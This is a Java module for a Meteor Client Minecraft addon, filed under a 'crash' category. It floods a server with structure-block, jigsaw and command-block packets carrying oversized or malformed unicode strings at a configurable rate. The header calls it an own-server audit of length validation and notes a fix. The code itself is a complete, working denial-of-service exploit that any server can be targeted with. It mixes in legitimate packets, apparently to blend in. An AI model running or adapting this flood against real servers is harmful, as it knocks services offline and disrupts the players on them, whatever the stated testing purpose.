package com.example.addon.modules.crash;

import com.example.addon.AddonTemplate;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.packets.PacketEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.*;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.core.BlockPos;
import net.minecraft.core.Vec3i;
import net.minecraft.network.protocol.game.ServerboundSetCommandBlockPacket;
import net.minecraft.network.protocol.game.ServerboundSetJigsawBlockPacket;
import net.minecraft.network.protocol.game.ServerboundSetStructureBlockPacket;
import net.minecraft.resources.Identifier;
import net.minecraft.world.level.block.Mirror;
import net.minecraft.world.level.block.Rotation;
import net.minecraft.world.level.block.entity.CommandBlockEntity;
import net.minecraft.world.level.block.entity.JigsawBlockEntity;
import net.minecraft.world.level.block.entity.StructureBlockEntity;
import net.minecraft.world.level.block.state.properties.StructureMode;

/**
 * AUDIT: Structure / Jigsaw / Command-Block String Flood
 *
 * The structure-block, jigsaw, and command-block update packets each carry
 * free-form string fields (structure name + metadata, jigsaw final-state,
 * command-block command) that the less-trodden GUIs rarely length-check on the
 * client. This sends those packets with an oversized string in each field, at a
 * configurable rate, to test the server's length validation on these inputs.
 *
 * These are normally op-gated, but the packet is still parsed/handled before the
 * permission outcome on many implementations - so an unbounded string field is a
 * memory/CPU surface regardless of whether the edit ultimately applies.
 *
 * Patch signal: enforce strict maximum lengths on every string field of these
 * packets at decode time, and reject (don't merely ignore) over-length input
 * before allocating or processing it.
 *
 * Run against your OWN local server only.
 */
public class StructureStringFlood extends Module {
    public enum Target { STRUCTURE, JIGSAW, COMMAND_BLOCK, ALL }
    public enum Content { FILLER, ZERO_WIDTH, BIDI, COMBINING, SURROGATES, NUL_CTRL, MIXED }

    private final SettingGroup sgGeneral = this.settings.getDefaultGroup();

    private final Setting<Target> target = sgGeneral.add(new EnumSetting.Builder<Target>()
        .name("target").description("Which packet's string fields to flood.")
        .defaultValue(Target.ALL).build()
    );
    private final Setting<Content> content = sgGeneral.add(new EnumSetting.Builder<Content>()
        .name("content")
        .description("FILLER = plain chars (length test). The rest are content edge cases that pass a length-only sanitizer.")
        .defaultValue(Content.FILLER).build()
    );
    private final Setting<Integer> length = sgGeneral.add(new IntSetting.Builder()
        .name("string-length").description("Characters in each oversized string field.")
        .defaultValue(30000).range(64, 2000000).sliderRange(1000, 100000).build()
    );
    private final Setting<Integer> amount = sgGeneral.add(new IntSetting.Builder()
        .name("packets-per-tick").description("Packets sent each tick.")
        .defaultValue(20).min(1).sliderMax(500).build()
    );

    private final TestCadence cadence = new TestCadence(sgGeneral);
    private final PreStress preStress = new PreStress(sgGeneral);
    private final GracefulResponse gr = new GracefulResponse(sgGeneral);

    private final Setting<Boolean> autoDisable = sgGeneral.add(new BoolSetting.Builder()
        .name("auto-disable").description("Disable when kicked from the server.")
        .defaultValue(true).build()
    );
    private final Setting<Boolean> showStats = sgGeneral.add(new BoolSetting.Builder()
        .name("show-stats").description("Print tick + packet count on deactivate.")
        .defaultValue(true).build()
    );

    private int ticksActive = 0, packetsSent = 0;

    public StructureStringFlood() {
        super(AddonTemplate.CRASH_CATEGORY, "structure-string-flood",
            "Floods structure/jigsaw/command-block packets with oversized or unicode-edge string fields. Tests string length + content validation.");
    }

    private String bigString() {
        return content.get() == Content.FILLER
            ? "A".repeat(length.get())
            : NastyText.build(NastyText.Kind.valueOf(content.get().name()), length.get());
    }

    @Override
    public void onActivate() {
        ticksActive = 0; packetsSent = 0;
        cadence.onActivate(); gr.onActivate(this); preStress.onActivate(this);
    }

    @EventHandler
    private void onTick(TickEvent.Pre event) {
        if (mc.player == null) return;
        ticksActive++;
        gr.tick();
        if (!cadence.shouldFire()) return;
        BlockPos pos = mc.player.blockPosition();
        String big = bigString();

        for (int i = 0; i < amount.get(); i++) {
            switch (target.get()) {
                case STRUCTURE -> sendStructure(pos, big);
                case JIGSAW -> sendJigsaw(pos, big);
                case COMMAND_BLOCK -> sendCommandBlock(pos, big);
                case ALL -> { sendStructure(pos, big); sendJigsaw(pos, big); sendCommandBlock(pos, big); }
            }
        }
        gr.markFired();
        TestCadence.sendLegit(mc.player, cadence.legitRatio());
    }

    private void sendStructure(BlockPos pos, String big) {
        mc.player.connection.send(new ServerboundSetStructureBlockPacket(
            pos, StructureBlockEntity.UpdateType.UPDATE_DATA, StructureMode.DATA,
            big, BlockPos.ZERO, new Vec3i(1, 1, 1),
            Mirror.NONE, Rotation.NONE, big,
            true, false, false, true, 1.0f, 0L));
            packetsSent++;
    }

    private void sendJigsaw(BlockPos pos, String big) {
        Identifier id = Identifier.fromNamespaceAndPath("minecraft", "empty");
        mc.player.connection.send(new ServerboundSetJigsawBlockPacket(
            pos, id, id, id, big, JigsawBlockEntity.JointType.ALIGNED, 0, 0));
            packetsSent++;
    }

    private void sendCommandBlock(BlockPos pos, String big) {
        mc.player.connection.send(new ServerboundSetCommandBlockPacket(
            pos, big, CommandBlockEntity.Mode.REDSTONE, false, false, false));
            packetsSent++;
    }

    @Override
    public void onDeactivate() {
        if (showStats.get()) {
            info("Summary: %d ticks active, %d packets sent.", ticksActive, packetsSent);
            gr.report(l -> info("%s", l));
        }
        preStress.onDeactivate();
    }

    @EventHandler
    private void onReceivePacket(PacketEvent.Receive event) { gr.onReceive(event.packet); }

    @EventHandler
    private void onGameLeft(GameLeftEvent event) {
        gr.onKick();
        if (autoDisable.get() && isActive()) toggle();
    }
}
